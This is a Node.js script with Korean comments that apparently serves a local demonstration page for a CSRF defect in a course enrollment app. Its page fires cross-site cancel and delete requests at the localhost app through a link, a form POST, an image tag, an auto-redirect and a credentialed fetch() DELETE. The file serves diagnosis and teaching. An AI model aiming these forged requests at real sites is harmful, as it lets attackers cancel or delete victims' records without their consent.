// 결함 5를 브라우저에서 확인할 때 여는 페이지다. 공격자가 만든 사이트의 페이지를 대신한다. CI는 실행하지 않는다.
// 보고서: docs/diagnosis/defect-5.md
//
// 사용법: node .github/scripts/defects/defect-5-attacker.mjs <신청 id>
//   학생은 Next.js 서버를 http://localhost:3000으로 열고 로그인한다(WEB_BASE 환경 변수로 바꿀 수 있다).
//   이 스크립트는 페이지를 http://127.0.0.1:4812/에서 연다. localhost와 127.0.0.1은 다른 사이트이므로,
//   브라우저는 이 페이지에서 시작된 요청을 다른 사이트에서 시작된 요청으로 다룬다.
//   같은 127.0.0.1의 다른 포트에서 열면 같은 사이트가 되어 폼의 POST와 이미지에도 SameSite=Lax 쿠키가 포함된다.
import { createServer } from 'node:http';

const id = process.argv[2];
if (!id || !/^[\w-]+$/.test(id)) {
  console.error('사용법: node .github/scripts/defects/defect-5-attacker.mjs <신청 id>');
  process.exit(2);
}
const WEB_BASE = process.env.WEB_BASE ?? 'http://localhost:3000';
const PORT = 4812;
const cancelUrl = `${WEB_BASE}/api/enrollments/${id}/cancel`;
const deleteUrl = `${WEB_BASE}/api/enrollments/${id}`;

// /는 링크, 폼, 이미지, fetch()의 DELETE 버튼이 있는 페이지이고, /auto는 열리면 스크립트가 취소 주소로 이동하는 페이지다.
const pages = {
  '/': `<!doctype html><meta charset="utf-8"><title>attacker</title>
<h1>공격자가 만든 페이지</h1>
<p><a href="${cancelUrl}">1. 링크</a></p>
<form method="post" action="${cancelUrl}"><button>2. 폼 POST</button></form>
<p>3. 이미지: <img src="${cancelUrl}" alt="" width="1" height="1"></p>
<p><a href="/auto">4. 스크립트로 이동하는 페이지</a></p>
<p><button id="del">5. fetch()로 DELETE</button> <span id="out"></span></p>
<script>
document.getElementById('del').onclick = async () => {
  try {
    const res = await fetch(${JSON.stringify(deleteUrl)}, { method: 'DELETE', credentials: 'include' });
    document.getElementById('out').textContent = 'status ' + res.status;
  } catch (error) {
    document.getElementById('out').textContent = String(error);
  }
};
</script>`,
  '/auto': `<!doctype html><meta charset="utf-8"><title>attacker</title>
<p>이 페이지는 열리면 스크립트로 취소 주소로 이동한다.</p>
<script>location.href = ${JSON.stringify(cancelUrl)};</script>`,
};

createServer((req, res) => {
  const page = pages[new URL(req.url, 'http://127.0.0.1').pathname];
  res.writeHead(page ? 200 : 404, { 'content-type': 'text/html; charset=utf-8' });
  res.end(page ?? 'not found');
}).listen(PORT, '127.0.0.1', () => {
  console.log(`공격자가 만든 페이지: http://127.0.0.1:${PORT}/ (취소 주소: ${cancelUrl})`);
});
